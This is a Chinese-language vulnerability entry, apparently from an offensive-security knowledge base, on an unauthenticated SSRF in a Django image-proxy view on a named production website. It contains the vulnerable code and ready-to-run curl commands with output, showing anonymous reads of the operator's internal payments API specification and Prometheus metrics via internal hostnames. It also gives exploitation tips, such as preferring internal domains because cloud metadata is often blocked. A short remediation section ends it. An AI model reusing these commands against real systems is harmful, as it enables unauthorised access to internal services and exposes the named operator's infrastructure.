# Django 图片代理 image_proxy_view 未授权 SSRF（生产匿名可读内网）

## 1. 漏洞本质

Django 视图 `image_proxy_view`：先按路径段 `image_hash` 查缓存，未命中则**直接取 `?url=` 查询参数**作为出站目标：

```python
# apps/<app>/views.py（源码坐实）
def image_proxy_view(request, image_hash):
    original_url = cache.get(f"image_proxy_url_{image_hash}") or request.GET.get("url")
    resp = requests.get(original_url, timeout=10, stream=True)   # 无协议/host/内网校验
    return HttpResponse(resp.content, content_type=resp.headers.get("Content-Type"))

def generate_image_proxy_url(original_url):
    key = hashlib.md5(original_url.encode()).hexdigest()          # 路径段 = md5(原图 URL)
    ...
```

三个成立条件同时具备：

- **无认证**：视图未挂任何 permission/装饰器，匿名可打；
- **无目标校验**：不限制协议、不查 host 黑名单/RFC1918/localhost；
- **跟随重定向 + 回显响应体**：不是盲 SSRF，读得到内容。

`image_hash` 只作缓存键，与 url 参数无绑定 ⇒ 可填任意串（`deadbeef`），无需真实图片。

## 2. 复现（生产实测，匿名）

```bash
H='https://tiltrips.com'
P='/cdn/images/deadbeef/'          # hash 任意

# ① 对照：不带 url → 只查缓存 → 404，不出站
curl -sS --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' "$H/cdn/images/zzz-not-a-hash/"
# => 404   "Image not found"

# ② 外网：服务端代取并回显
curl -sS --noproxy '*' -w '\n%{http_code} %{content_type} %{size_download}\n' -G \
  --data-urlencode 'url=https://example.com/' "$H$P"
# => 200 text/html 576   <title>Example Domain</title>

# ③ 内网：从生产 VPC 读内部 OpenAPI
curl -sS --noproxy '*' -o openapi.yaml -w '%{http_code} %{content_type} %{size_download}\n' -G \
  --data-urlencode 'url=http://payments.internal.mt-prod.ue2.monkeytilt.pro/api/v1/docs/openapi.yaml' "$H$P"
# => 200 application/yaml 10553
#    首行 openapi: 3.1.0；servers 含 payments.internal.mt-prod / .dev

# ④ 内网 Prometheus 指标（版本/环境标签外带）
curl -sS --noproxy '*' -w '\n%{http_code} %{content_type} %{size_download}\n' -G \
  --data-urlencode 'url=http://tiltrips.mt-prod.ue2.monkeytilt.pro/metrics' "$H$P"
# => 200 text/plain 145496
#    monkeytilt_app_info{debug="False",environment="prod",version="0.13.218"} 1.0
```

同法读到内网 CMS（og-cms）的 `/server/health`。

## 3. 判据

| 条件 | 结论 |
|---|---|
| 无 url 参数 → 404 且无出站 | 视图仅在缓存未命中时才用 url，对照有效 |
| url=example.com → 200 且正文是 example.com 页面 | 服务端确实发起出站 GET 并回显 |
| url=内网域名 → 200 且返回内网独有内容 | 生产 VPC 内网可达，SSRF 成立 |
| Content-Type/大小随目标变化 | 非盲、可外带任意文本/二进制 |

## 4. 影响边界（务必如实记录）

实测本通道为「**任意内网/外网 2xx GET 读取 + 回显**」：

- 读完可用：内网 API 文档（OpenAPI，出全量接口/参数/签名方式）、Prometheus `/metrics`（环境、版本、队列、错误计数）、健康检查、Django admin 等无鉴权面；
- 读不到：被 Okta/OIDC 保护的管理页（`/config/secrets/`、`/api-keys/` 返回 200 但正文是 `<title>… Sign In</title>`）。**不要把登录页当成读到配置**；
- 云元数据 `169.254.169.254` 常被目标侧网络策略拦，优先用内网域名。

## 5. 与其他条目的关系（避免走错）

- 同品牌 monkeytilt 系 `launch.<brand>` 的 `/?url=`、`assets-*` 的 `/_next/image?url=` 是**已证否**（全部 400 `Invalid URL`），见 KB「URL 抓取代理/Next.js 图片优化器的 SSRF 判据与私网 DNS 泄露边界」。同一个品牌的另一个域名不可用，不代表这个域名的自研 Django 代理不可用 —— 一切以对照实验为准。
- 判 SSRF 之前先做「无参 404 / 外网回显 / 内网回显」三步，避免把缺参报错当可用。

## 6. 修复建议

`url` 参数必须落白名单（仅自家 CDN 域），拒绝非 http(s)、解析后二次校验 IP 不属于 RFC1918/loopback/link-local，并关闭跟随重定向。
